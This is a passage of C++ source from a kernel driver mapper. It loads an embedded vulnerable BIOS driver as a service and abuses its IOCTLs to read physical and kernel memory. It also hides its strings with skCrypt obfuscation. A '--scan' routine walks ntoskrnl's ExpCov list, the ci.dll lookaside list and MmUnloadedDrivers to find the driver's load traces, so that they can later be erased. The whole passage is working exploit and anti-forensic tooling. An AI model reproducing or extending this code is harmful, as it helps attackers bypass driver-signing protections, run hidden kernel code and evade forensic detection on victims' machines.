			MAPPER_LOG( << skCrypt( "[-] stale cleanup unload 0x" ) << std::hex << unload_status << std::dec << '\n' );
			return false;
		};

		if ( is_running( ) )
		{
			MAPPER_LOG( << skCrypt( "[-] stale driver still active after cleanup\n" ) );
			return false;
		};

		MAPPER_LOG( << skCrypt( "[+] stale vulnerable driver removed\n" ) );
		return true;
	};

	NTSTATUS load( bool log_success )
	{
		auto status = accquire_debug_privilege( );
		if ( !NT_SUCCESS( status ) )
		{
			MAPPER_LOG( << skCrypt( "[-] vulnerable driver: SeDebugPrivilege 0x" ) << std::hex << status << std::dec << '\n' );
			return status;
		};

		srand( ( unsigned )time( NULL ) * GetCurrentThreadId( ) );

		resident_driver_reused = false;

		if ( is_running( ) )
		{
			if ( !unload_stale_vulnerable_driver( ) )
			{
				// The device object outlived its service record, which means the driver is loaded
				// and cannot be unloaded. Reuse it rather than failing the whole mapping.
				if ( !open_device_handle( ) )
				{
					MAPPER_LOG( << skCrypt( "[-] remove leftover vulnerable driver before continuing\n" ) );
					return STATUS_OBJECT_NAME_COLLISION;
				};

				ntoskrnl_address = get_kernel_module_address( std::string( skCrypt( "ntoskrnl.exe" ) ) );
				if ( !ntoskrnl_address )
				{
					CloseHandle( h_device );
					h_device = INVALID_HANDLE_VALUE;
					MAPPER_LOG( << skCrypt( "[-] vulnerable driver: ntoskrnl base\n" ) );
					return STATUS_BAD_DLL_ENTRYPOINT;
				};

				resident_driver_reused = true;
				MAPPER_LOG( << skCrypt( "[!] reusing resident BiosToolCommonDriver (cannot be unloaded without a reboot)\n" ) );
				return STATUS_SUCCESS;
			};
		};

		cached_driver_name.clear( );

		const std::wstring temp_directory = get_temp_path( );
		if ( temp_directory.empty( ) )
		{
			MAPPER_LOG( << skCrypt( "[-] vulnerable driver: empty temp path\n" ) );
			return STATUS_UNSUCCESSFUL;
		};

		const std::wstring service_name = get_driver_name_w( );
		const std::wstring driver_path = temp_directory + std::wstring( skCrypt( L"\\" ) ) + service_name;

		_wremove( driver_path.c_str( ) );

		if ( !util::create_file_from_memory(
			driver_path,
			reinterpret_cast< const char* >( resource::driver ),
			sizeof( resource::driver ) ) )
		{
			MAPPER_LOG( << skCrypt( "[-] vulnerable driver: write file failed (err " ) << GetLastError( ) << skCrypt( ")\n" ) );
			std::wcout << skCrypt( L"[-] path: " ) << driver_path << L'\n';
			return STATUS_DISK_OPERATION_FAILED;
		};

		status = service::start( driver_path, service_name );
		if ( !NT_SUCCESS( status ) )
		{
			MAPPER_LOG( << skCrypt( "[-] vulnerable driver: service 0x" ) << std::hex << status << std::dec << '\n' );
			_wremove( driver_path.c_str( ) );
			return status;
		};

		h_device = CreateFileW(
			skCrypt( L"\\\\.\\BiosToolCommonDriver" ),
			GENERIC_READ | GENERIC_WRITE,
			0,
			nullptr,
			OPEN_EXISTING,
			FILE_ATTRIBUTE_NORMAL,
			NULL );

		if ( !h_device || h_device == INVALID_HANDLE_VALUE )
		{
			MAPPER_LOG( << skCrypt( "[-] vulnerable driver: open \\\\.\\BiosToolCommonDriver failed\n" ) );
			unload( );
			return STATUS_NOT_FOUND;
		};

		if ( !h_device || h_device == INVALID_HANDLE_VALUE )
		{
			MAPPER_LOG( << skCrypt( "[-] vulnerable driver: no device handle\n" ) );
			return STATUS_NOT_FOUND;
		};

		ntoskrnl_address = get_kernel_module_address( std::string( skCrypt( "ntoskrnl.exe" ) ) );
		if ( ntoskrnl_address == 0 )
		{
			MAPPER_LOG( << skCrypt( "[-] vulnerable driver: ntoskrnl base\n" ) );
			unload( );
			return STATUS_BAD_DLL_ENTRYPOINT;
		};

		IMAGE_DOS_HEADER dos_header = {0};
		if ( !read_memory( ntoskrnl_address, &dos_header, sizeof ( IMAGE_DOS_HEADER )) ||
			dos_header.e_magic != IMAGE_DOS_SIGNATURE )
		{
			MAPPER_LOG( << skCrypt( "[-] vulnerable driver: ntos DOS header\n" ) );

			// DIAG (sessione 3): dump the raw translate_va response for the ntos base to tell
			// "driver read broken" from "physical address above 4 GB" (physical path only
			// consumes the low 32 bits; the memcpy fallback cannot bootstrap off the same read).
			{
				BIOS_DRIVER_STATUS_VALUE resp = {0};
				DWORD bytes_returned = 0;
				uint64_t va = ntoskrnl_address;
				const bool ok = DeviceIoControl( h_device, ioctl_translate_va, &va, sizeof( va ),
					&resp, sizeof( resp ), &bytes_returned, nullptr );
				const DWORD gle = GetLastError( );
				MAPPER_LOG( << skCrypt( "[dbg] translate_va ok=" ) << ok
					<< skCrypt( " gle=" ) << gle
					<< skCrypt( " status=0x" ) << std::hex << resp.status
					<< skCrypt( " value=0x" ) << resp.value << std::dec << '\n' );
				if ( ok && resp.status == 0 && resp.value && resp.value > 0xFFFFFFFFull )
					MAPPER_LOG( << skCrypt( "[dbg] physical address above 4GB: physical read path cannot address it\n" ) );

				// Session-3 probe: does ioctl_physical_read actually consume the full 64-bit
				// physical address, or only its low 32 bits? A valid MZ here disproves the
				// low-32 assumption and unlocks the whole physical path above 4 GB (the handler
				// input is a 64-bit field; "low 32 bits only" was never verified against the
				// closed-source BiosToolCommonDriver). Read-only probe, safe either way.
				if ( ok && resp.status == 0 && resp.value )
				{
					alignas( 16 ) uint8_t probe_io[ sizeof( BIOS_PHYSICAL_READ_OUTPUT ) ] = {0};
					*reinterpret_cast< uint64_t* >( probe_io ) = resp.value;
					*reinterpret_cast< uint32_t* >( probe_io + 8 ) = 0x40;
					DWORD probe_returned = 0;
					const bool probe_ok = DeviceIoControl( h_device, ioctl_physical_read, probe_io, 0x10,
						probe_io, sizeof( probe_io ), &probe_returned, nullptr );
					const DWORD probe_gle = GetLastError( );
					const uint32_t probe_status = *reinterpret_cast< uint32_t* >( probe_io );
					const uint16_t probe_magic = *reinterpret_cast< uint16_t* >( probe_io + 8 );
					MAPPER_LOG( << skCrypt( "[dbg] physical probe full-PA: ok=" ) << probe_ok
						<< skCrypt( " gle=" ) << probe_gle
						<< skCrypt( " status=0x" ) << std::hex << probe_status
						<< skCrypt( " magic=0x" ) << probe_magic << std::dec << '\n' );
					if ( probe_ok && probe_status == 0 && probe_magic == IMAGE_DOS_SIGNATURE )
						MAPPER_LOG( << skCrypt( "[dbg] physical probe: MZ at full PA -> handler addresses above 4GB fine\n" ) );
					else
						MAPPER_LOG( << skCrypt( "[dbg] physical probe: no MZ -> handler truncates to low 32 bits\n" ) );
				}
			}

			unload( );
			return STATUS_INVALID_IMAGE_FORMAT;
		};

		if ( dos_header.e_lfanew < sizeof ( IMAGE_DOS_HEADER) ||
			dos_header.e_lfanew > 0x1000 )
		{
			MAPPER_LOG( << skCrypt( "[-] vulnerable driver: ntos e_lfanew\n" ) );
			unload( );
			return STATUS_INVALID_IMAGE_FORMAT;
		};

		const ULONG64 nt_header_address = ntoskrnl_address + static_cast< ULONG64 > ( dos_header.e_lfanew );
		IMAGE_NT_HEADERS64 nt_local = {};
		if ( !read_memory( nt_header_address, &nt_local, sizeof ( IMAGE_NT_HEADERS64 )) ||
			nt_local.Signature != IMAGE_NT_SIGNATURE ||
			nt_local.OptionalHeader.Magic != IMAGE_NT_OPTIONAL_HDR64_MAGIC )
		{
			MAPPER_LOG( << skCrypt( "[-] vulnerable driver: ntos not PE32+\n" ) );
			unload( );
			return STATUS_INVALID_IMAGE_FORMAT;
		};

		if ( log_success )
			MAPPER_LOG( << skCrypt( "[+] vulnerable driver loaded\n" ) );
		return STATUS_SUCCESS;
	};

	// -----------------------------------------------------------------------
	// Session 3d: --scan evidence dump.
	//
	// Walks the ExpCov list, the ci.dll lookaside accessor target and
	// (when exported) MmUnloadedDrivers, dumping every node with a hex header
	// and probing UNICODE_STRING candidates at every 8-byte offset (inline and
	// via pointer). Purpose: see which nodes survive a previous
	// perform_load_trace_cleanup + unload cycle - identified by their random
	// service name - so the removal routines can be implemented against the
	// real structures instead of guesses.
	// -----------------------------------------------------------------------

	static uint64_t scan_read_qword( uintptr_t address )
	{
		uint64_t value = 0;
		if ( !read_memory( address, &value, sizeof( value )) )
			return 0;
		return value;
	};

	static bool scan_printable_wstring( uintptr_t buffer_address, uint32_t length, std::string& out )
	{
		if ( !length || length > 1024 || ( length & 1 ) )
			return false;
		if ( ( buffer_address >> 48 ) != 0xFFFF )
			return false;

		std::vector< wchar_t > wide( length / 2 + 1, 0 );
		if ( !read_memory( buffer_address, wide.data( ), length ))
			return false;

		for ( uint32_t i = 0; i < length / 2; ++i )
		{
			if ( wide[ i ] < 0x20 || wide[ i ] > 0x7E )
				return false;
		};

		out.assign( wide.begin( ), wide.begin( ) + ( length / 2 ));
		return true;
	};

	static void scan_dump_bytes( const char* label, uintptr_t address, uint32_t size )
	{
		std::vector< uint8_t > bytes( size, 0 );
		if ( !read_memory( address, bytes.data( ), size ))
		{
			MAPPER_LOG( << "[scan] " << label << skCrypt( ": read fail @0x" ) << std::hex << address << std::dec << '\n' );
			return;
		};

		static const char digits[] = "0123456789ABCDEF";
		std::string hex;
		hex.reserve( size * 3 );
		for ( uint32_t i = 0; i < size; ++i )
		{
			hex += digits[ bytes[ i ] >> 4 ];
			hex += digits[ bytes[ i ] & 0x0F ];
			hex += ' ';
		};

		MAPPER_LOG( << "[scan] " << label << skCrypt( " @0x" ) << std::hex << address << std::dec
					<< skCrypt( ":\n" ) << hex << '\n' );
	};

	static void scan_probe_offsets( const char* label, uintptr_t entry )
	{
		// Session 3e fix: real UNICODE_STRING layout is { u16 Length; u16 MaximumLength;
		// pad; wchar_t* Buffer @ +8 }. The old parse read Buffer as a qword at +4, which
		// shifts the pointer by the pad - scan_printable_wstring then validated a mangled
		// value and no inline string could ever print. Range extended to 0xF0: the ci
		// lookaside dump shows a pointer to node+0xF0, so entries are bigger than 0x60.
		for ( uint32_t off = 0; off <= 0xF0; off += 8 )
		{
			uint16_t length = 0;
			uint16_t max_length = 0;
			if ( !read_memory( entry + off, &length, sizeof( length )) )
				continue;
			if ( !read_memory( entry + off + 2, &max_length, sizeof( max_length )) )
				continue;
			const uint64_t buffer = scan_read_qword( entry + off + 8 );

			if ( length && max_length >= length )
			{
				std::string text;
				if ( scan_printable_wstring( buffer, length, text ))
					MAPPER_LOG( << "[scan] " << label << skCrypt( " str+0x" ) << std::hex << off
							<< std::dec << skCrypt( " = \"" ) << text << skCrypt( "\"\n" ) );
			};
		};

		// Pointer-to-UNICODE_STRING probe (Buffer at target+8, same layout fix).
		for ( uint32_t off = 0; off <= 0xF0; off += 8 )
		{
			const uint64_t pointer = scan_read_qword( entry + off );
			if ( !pointer || ( pointer >> 48 ) != 0xFFFF )
				continue;

			uint16_t length = 0;
			if ( !read_memory( pointer, &length, sizeof( length )) || !length || length > 1024 )
				continue;
			const uint64_t buffer = scan_read_qword( pointer + 8 );

			std::string text;
			if ( scan_printable_wstring( buffer, length, text ))
				MAPPER_LOG( << "[scan] " << label << skCrypt( " str*+0x" ) << std::hex << off
						<< std::dec << skCrypt( " = \"" ) << text << skCrypt( "\"\n" ) );
		};
	};

	// Session 3e: walk a single link direction of a LIST_ENTRY head. The ci lookaside
	// head died on Flink after one scrambled free slot (0x...578000 is page-aligned slab
	// base); live entries may only be reachable through Blink. Same canonical guard,
	// separate label suffix (f = Flink chain, b = Blink chain).
	static void scan_walk_chain( const char* label, uintptr_t head, uint32_t max_nodes, const char link )
	{
		const uintptr_t offset = link == 'b' ? 8 : 0;

		uintptr_t node = scan_read_qword( head + offset );
		for ( uint32_t i = 0; node && i < max_nodes; ++i )
		{
			if ( node == head )
			{
				MAPPER_LOG( << "[scan] " << label << skCrypt( ": wrapped to head after " ) << i
						<< skCrypt( " node(s)\n" ) );
				break;
			};

			// Guard: a corrupted Flink makes the walker read a garbage address through
			// the vulnerable driver's physical handler -> BSOD. Only dump canonical
			// kernel pointers; stop (after logging the bad one) otherwise.
			if ( ( node >> 48 ) != 0xFFFF )
			{
				MAPPER_LOG( << "[scan] " << label << skCrypt( ": non-canonical node 0x" )
						<< std::hex << node << std::dec << skCrypt( " after " ) << i
						<< skCrypt( " node(s), stopping\n" ) );
				break;
			};

			// Session 3f guard: canonical does not mean translated. A garbage-but-canonical
			// VA can still be served by translate_va and then read blind through the
			// physical handler (BSOD candidate). Verify the translation before touching
			// the node; stop the walk on the first untranslatable address.
			uint64_t node_physical = 0;
			if ( !get_physical_address( node, &node_physical ) )
			{
				MAPPER_LOG( << "[scan] " << label << skCrypt( ": node 0x" ) << std::hex << node
						<< std::dec << skCrypt( " does not translate, stopping\n" ) );
				break;
			};

			const std::string node_label = std::string( label ) + '[' + link + std::to_string( i ) + ']';

			scan_dump_bytes( node_label.c_str( ), node, 0x100 );
			scan_probe_offsets( node_label.c_str( ), node );

			const uintptr_t next = scan_read_qword( node + offset );
			if ( !next || next == node )
				break;
			node = next;
		};
	};

	static void scan_walk_list( const char* label, uintptr_t head, uint32_t max_nodes )
	{
		if ( !head )
		{
			MAPPER_LOG( << "[scan] " << label << skCrypt( ": resolved head is null\n" ) );
			return;
		};

		MAPPER_LOG( << "[scan] == " << label << skCrypt( " head @0x" ) << std::hex << head << std::dec << '\n' );
		scan_dump_bytes( "head", head, 0x40 );

		scan_walk_chain( label, head, max_nodes, 'f' );
		scan_walk_chain( label, head, max_nodes, 'b' );
	};

	// Session 3e: ExpCov anchor WITHOUT code patterns. Both RIP-relative patterns died on
	// this kernel build (and clear_exp_cov_unloaded_drivers returns true even when the
	// pattern is missing, so "cleaned: ExpCov" was always a false positive here).
	// ExpCovListHead is a LIST_ENTRY global in ntoskrnl .data, so: scan every
	// list-head-shaped slot there (self-referential pair, or two canonical kernel
	// pointers), read the first node of each and look for the random service name.
	// A name hit IS the list - immune to ntoskrnl build drift, no offset guessing.
	static void scan_exp_cov_data_candidates( const std::string& name )
	{
		ULONG data_size = 0;
		const uintptr_t data = find_section_kernel( skCrypt( ".data" ), ntoskrnl_address, &data_size );
		if ( !data || !data_size )
		{
			MAPPER_LOG( << skCrypt( "[scan] ExpCov data scan: no .data section\n" ) );
			return;
		};

		auto section = std::make_unique< uint8_t[] >( data_size );
		if ( !read_memory( data, section.get( ), data_size ))
		{
			MAPPER_LOG( << skCrypt( "[scan] ExpCov data scan: .data read fail (size " ) << data_size << skCrypt( ")\n" ) );
			return;
		};

		MAPPER_LOG( << skCrypt( "[scan] ExpCov data scan: .data loaded @0x" ) << std::hex << data
				<< skCrypt( " size=0x" ) << data_size << std::dec << '\n' );

		const uintptr_t section_end = data + data_size;
		auto qword_at = [ & ]( uintptr_t va ) -> uint64_t
		{
			if ( va < data || va + 8 > section_end )
				return 0;
			uint64_t value = 0;
			std::memcpy( &value, section.get( ) + ( va - data ), sizeof( value ));
			return value;
		};
		auto contains_name = [ & ]( const std::string& text ) -> bool
		{
			return !name.empty( ) && text.find( name ) != std::string::npos;
		};

		uint32_t candidates = 0;
		uint32_t hits = 0;
		for ( uintptr_t va = data; va + 16 <= section_end; va += 8 )
		{
			const uint64_t flink = qword_at( va );
			const uint64_t blink = qword_at( va + 8 );
			const bool self_referential = flink == va && blink == va;
			const bool two_canonical = ( flink >> 48 ) == 0xFFFF && ( blink >> 48 ) == 0xFFFF;
			if ( !self_referential && !two_canonical )
				continue;
			++candidates;

			// Session 3f: progress every 256 candidates (write-through evidence file makes
			// these durable) so a crash mid-scan leaves the exact scan position behind.
			if ( candidates % 256 == 0 )
				MAPPER_LOG( << skCrypt( "[scan] ExpCov data scan: " ) << candidates
						<< skCrypt( " candidate(s), va=0x" ) << std::hex << va << std::dec << '\n' );

			// Empty list: nothing to probe.
			const uintptr_t node = flink;
			if ( node == va || ( node >> 48 ) != 0xFFFF )
				continue;

			// Session 3f guard: read the first node only after translate_va succeeds.
			// A canonical but untranslated VA would otherwise be served a bogus PA and
			// read blind through the physical handler (BSOD candidate - hypothesis A).
			uint64_t node_physical = 0;
			if ( !get_physical_address( node, &node_physical ) )
				continue;

			// Read the first node once, then parse UNICODE_STRING candidates locally
			// (inline at every 8-byte offset, and pointer-to-US) to keep the ioctl count
			// low across the potentially large candidate set.
			std::vector< uint8_t > node_bytes( 0x100, 0 );
			if ( !read_memory( node, node_bytes.data( ), node_bytes.size( ) ))
				continue;

			auto local_u16 = [ & ]( size_t offset ) -> uint16_t
			{
				uint16_t value = 0;
				std::memcpy( &value, node_bytes.data( ) + offset, sizeof( value ));
				return value;
			};
			auto local_qword = [ & ]( size_t offset ) -> uint64_t
			{
				uint64_t value = 0;
				std::memcpy( &value, node_bytes.data( ) + offset, sizeof( value ));
				return value;
			};

			bool name_hit = false;
			for ( uint32_t off = 0; off + 16 <= node_bytes.size( ); off += 8 )
			{
				// Inline UNICODE_STRING.
				const uint16_t length = local_u16( off );
				const uint16_t max_length = local_u16( off + 2 );
				if ( length && max_length >= length )
				{
					std::string text;
					if ( scan_printable_wstring( local_qword( off + 8 ), length, text ) && contains_name( text ))
						name_hit = true;
				};

				// Pointer-to-UNICODE_STRING.
				const uint64_t pointer = local_qword( off );
				if ( !pointer || ( pointer >> 48 ) != 0xFFFF )
					continue;

				// Session 3f guard: same translate_va check before reading the pointed-to
				// UNICODE_STRING (hypothesis C: canonical Buffer/US pointer, invalid body).
				uint64_t pointer_physical = 0;
				if ( !get_physical_address( pointer, &pointer_physical ) )
					continue;

				std::vector< uint8_t > us_bytes( 16, 0 );
				if ( !read_memory( pointer, us_bytes.data( ), us_bytes.size( ) ))
					continue;

				uint16_t pointed_length = 0;
				std::memcpy( &pointed_length, us_bytes.data( ), sizeof( pointed_length ));
				if ( !pointed_length || pointed_length > 1024 )
					continue;

				uint64_t pointed_buffer = 0;
				std::memcpy( &pointed_buffer, us_bytes.data( ) + 8, sizeof( pointed_buffer ));
				std::string text;
				if ( scan_printable_wstring( pointed_buffer, pointed_length, text ) && contains_name( text ))
					name_hit = true;
			};

			if ( name_hit )
			{
				++hits;
				MAPPER_LOG( << skCrypt( "[scan] ExpCov HIT head @0x" ) << std::hex << va << std::dec
						<< skCrypt( ": first node holds the service name\n" ) );
				scan_dump_bytes( "ExpCovHitHead", va, 0x20 );
				scan_dump_bytes( "ExpCovHitNode", node, 0x100 );
				scan_probe_offsets( "ExpCovHitNode", node );
			};
		};

		MAPPER_LOG( << skCrypt( "[scan] ExpCov data scan done: " ) << candidates
				<< skCrypt( " candidate head(s), " ) << hits << skCrypt( " name hit(s)\n" ) );
	};

	void scan_report( )
	{
		// Session 3d fix: write straight to the evidence file, flushed per line.
		// Session 3f fix: ofstream::flush only reaches the OS cache. The 24.12 00:50 BSOD
		// killed the dirty pages; NTFS replay kept the journaled truncate (mtime updated,
		// data gone) - that is why every run came back 0 bytes. Open the evidence with
		// FILE_FLAG_WRITE_THROUGH so every flushed line is pushed to disk and the last
		// line really is the crash point. Falls back to a plain ofstream if the
		// handle cannot be created.
		static std::ofstream scan_file = [ ]
		{
			const wchar_t* path = L"C:\\Users\\norum\\Desktop\\Rob run\\rebase\\mapper_scan_3d.txt";
			const HANDLE raw = CreateFileW( path, GENERIC_WRITE, FILE_SHARE_READ,
				nullptr, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL | FILE_FLAG_WRITE_THROUGH, nullptr );
			if ( raw != INVALID_HANDLE_VALUE )
			{
				const int descriptor = _open_osfhandle( reinterpret_cast< intptr_t >( raw ), _O_WRONLY );
				if ( descriptor != -1 )
				{
					FILE* file_handle = _fdopen( descriptor, "w" );
					if ( file_handle )
						return std::ofstream( file_handle );
					_close( descriptor );
				};
			}

			std::string narrow_path( path, path + wcslen( path ) );
			return std::ofstream( narrow_path, std::ios_base::out | std::ios_base::trunc );
		}( );
		mapper::scan_log_file = &scan_file;

		std::string scan_name;
		{
			// MAPPER_LOG streams into ostream<char>; the old wcout lines fed it
			// std::wstring. Names/paths are ASCII - narrow by cast, char-safe.
			const std::wstring name_w = get_driver_name_w( );
			const std::wstring path_w = get_driver_path( );
			std::string name( name_w.size( ), '\0' );
			std::string path( path_w.size( ), '\0' );
			for ( size_t i = 0; i < name_w.size( ); ++i )
				name[ i ] = static_cast< char >( name_w[ i ] );
			for ( size_t i = 0; i < path_w.size( ); ++i )
				path[ i ] = static_cast< char >( path_w[ i ] );
			MAPPER_LOG( << skCrypt( "[scan] service name: " ) << name << '\n' );
			scan_name.assign( name );
			MAPPER_LOG( << skCrypt( "[scan] temp image:   " ) << path << '\n' );
		};

		// ExpCov list (same patterns as clear_exp_cov_unloaded_drivers).
		uintptr_t cov_pattern = find_pattern_in_section_kernel( skCrypt( "PAGE" ), ntoskrnl_address,
			(PUCHAR)"\x48\x8D\x0D\x00\x00\x00\x00\x48\x8B\xD8\x48\x85\xC9\x74\x00", skCrypt( "xxx????xxxxxxx?x" ) );
		if ( !cov_pattern )
			cov_pattern = find_pattern_in_section_kernel( skCrypt( "PAGE" ), ntoskrnl_address,
				(PUCHAR)"\x48\x8D\x15\x00\x00\x00\x00\x48\x8B\xCB\xE8\x00\x00\x00\x00", skCrypt( "xxx????xxxxx????" ) );

		if ( cov_pattern )
		{
			const uintptr_t head = reinterpret_cast< uintptr_t >(
				resolve_relative_address( reinterpret_cast< PVOID >( cov_pattern ), 3, 7 ));
			scan_walk_list( "ExpCov", head, 64 );
		}
		else
			MAPPER_LOG( << skCrypt( "[scan] [-] ExpCov pattern not found\n" ) );

		// Name-based anchor regardless of pattern outcome: scan ntoskrnl .data for
		// list-head-shaped slots whose first node holds the service name.
		scan_exp_cov_data_candidates( scan_name );

		// ci.dll lookaside accessor target (same pattern as clear_ci_cache_lookaside_list).
		const uint64_t ci_base = get_kernel_module_address( std::string( skCrypt( "ci.dll" ) ) );
		if ( !ci_base )
		{
			MAPPER_LOG( << skCrypt( "[scan] [-] ci.dll not found\n" ) );
		}
		else
		{
			const uintptr_t accessor = find_pattern_in_section_kernel( skCrypt( "PAGE" ), ci_base,
				(PUCHAR)"\x48\x8B\x0D\x00\x00\x00\x00\x48\x85\xC9", skCrypt( "xxx????xxx" ) );
			if ( accessor )
			{
				const uintptr_t head = reinterpret_cast< uintptr_t >(
					resolve_relative_address( reinterpret_cast< PVOID >( accessor ), 3, 7 ));
				scan_walk_list( "CiLookaside", head, 48 );
			}
			else
				MAPPER_LOG( << skCrypt( "[scan] [-] ci accessor pattern not found\n" ) );
		};

		// MmUnloadedDrivers when exported.
		const uint64_t mm_unloaded = get_kernel_module_export( ntoskrnl_address, std::string( skCrypt( "MmUnloadedDrivers" ) ) );
		if ( mm_unloaded )
			scan_walk_list( "MmUnloadedDrivers", mm_unloaded, 32 );
		else
			MAPPER_LOG( << skCrypt( "[scan] MmUnloadedDrivers: no export, skipped\n" ) );

		mapper::scan_log_file = nullptr;
		scan_file.flush( );
		scan_file.close( );
	};
};
